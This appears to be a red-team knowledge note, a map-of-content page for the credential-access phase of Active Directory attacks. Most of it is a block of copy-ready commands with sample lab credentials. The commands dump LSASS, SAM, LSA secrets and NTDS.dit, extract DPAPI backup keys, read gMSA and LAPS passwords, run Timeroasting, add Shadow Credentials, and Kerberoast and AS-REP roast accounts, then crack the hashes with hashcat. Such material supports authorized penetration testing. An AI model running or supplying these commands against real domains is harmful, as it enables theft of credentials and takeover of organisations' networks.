---
note_id: AD-P3
title: "Credential Access"
type: phase_moc
impact_tier: moc
canvas_node_id: 46003c74b551
tags: [active-directory, phase-moc]
aliases: ["Credential Access"]
---

# Credential Access

---

### Objective
Convert access into credential material: LSASS, SAM/LSA/NTDS, DPAPI, gMSA/LAPS, Timeroast, Shadow Credentials, roasting.

### Exhaustive commands
```bash
# ── LSASS dump (remote) ──────────────────────────────────────────────
nxc smb 10.10.10.5 -u administrator -p 'Password123!' -M lsassy

# ── SAM / LSA / NTDS ─────────────────────────────────────────────────
impacket-secretsdump corp.local/administrator:'Password123!'@10.10.10.5
impacket-secretsdump -just-dc-ntds corp.local/administrator:'Password123!'@10.10.10.5

# ── DPAPI (domain backup key → all users) ────────────────────────────
DonPAPI.py corp.local/administrator:'Password123!'@10.10.10.5
dploot backupkeys -u administrator -p 'Password123!' -d corp.local -t 10.10.10.5

# ── gMSA password read ────────────────────────────────────────────────
nxc ldap dc.corp.local -u lowpriv -p 'Password123!' --gmsa
python3 gMSADumper.py -u lowpriv -p 'Password123!' -d corp.local

# ── LAPS password read ────────────────────────────────────────────────
nxc ldap dc.corp.local -u lowpriv -p 'Password123!' -M laps
bloodyAD -d corp.local -u lowpriv -p 'Password123!' \
  get object 'CN=WS01,CN=Computers,DC=corp,DC=local' --attr ms-Mcs-AdmPwd

# ── Timeroasting (unauthenticated computer hashes) ───────────────────
sudo ./timeroast.py 10.0.10.5 | tee ntp.txt
hashcat -m 31300 ntp.txt rockyou.txt

# ── Shadow Credentials ────────────────────────────────────────────────
python3 pywhisker.py -d corp.local -u attacker -p 'Passw0rd!' \
  --target victim --action add
certipy auth -pfx victim.pfx -dc-ip 10.10.10.5

# ── Kerberoasting / AS-REP ────────────────────────────────────────────
impacket-GetUserSPNs -request -dc-ip 10.10.10.5 \
  corp.local/lowpriv:'Password123!' -outputfile krb.txt
hashcat -m 13100 krb.txt rockyou.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

### Exit criteria
Hashes/tickets mapped to principals and **owned** status in BloodHound.

---

## Connections
- **Parent MOC:** [[03 - Credential Access]]
- **Upstream / Prerequisites:** [[02 - Initial Access & Foothold]] *(Stage 2 -> 3)*
- **Downstream / Next Steps:** [[04 - Domain Privilege Escalation]] *(Stage 3 -> 4)*

### Techniques in This Phase
- [[Kerberos ticket extraction]] (`AD-3-01`)
- [[dMSA Ouroboros credential extraction]] (`AD-3-02`)
- [[DPAPI - credential-vault decryption]] (`AD-3-03`)
- [[LSASS memory dumping]] (`AD-3-04`)
- [[Group Policy Preferences credential exposure]] (`AD-3-05`)
- [[SAM - LSA secrets dump]] (`AD-3-06`)
- [[Timeroasting]] (`AD-3-07`)
- [[NTDS.dit extraction]] (`AD-3-08`) `(Tier-0)`
- **Visual Map:** [[AD.canvas]]
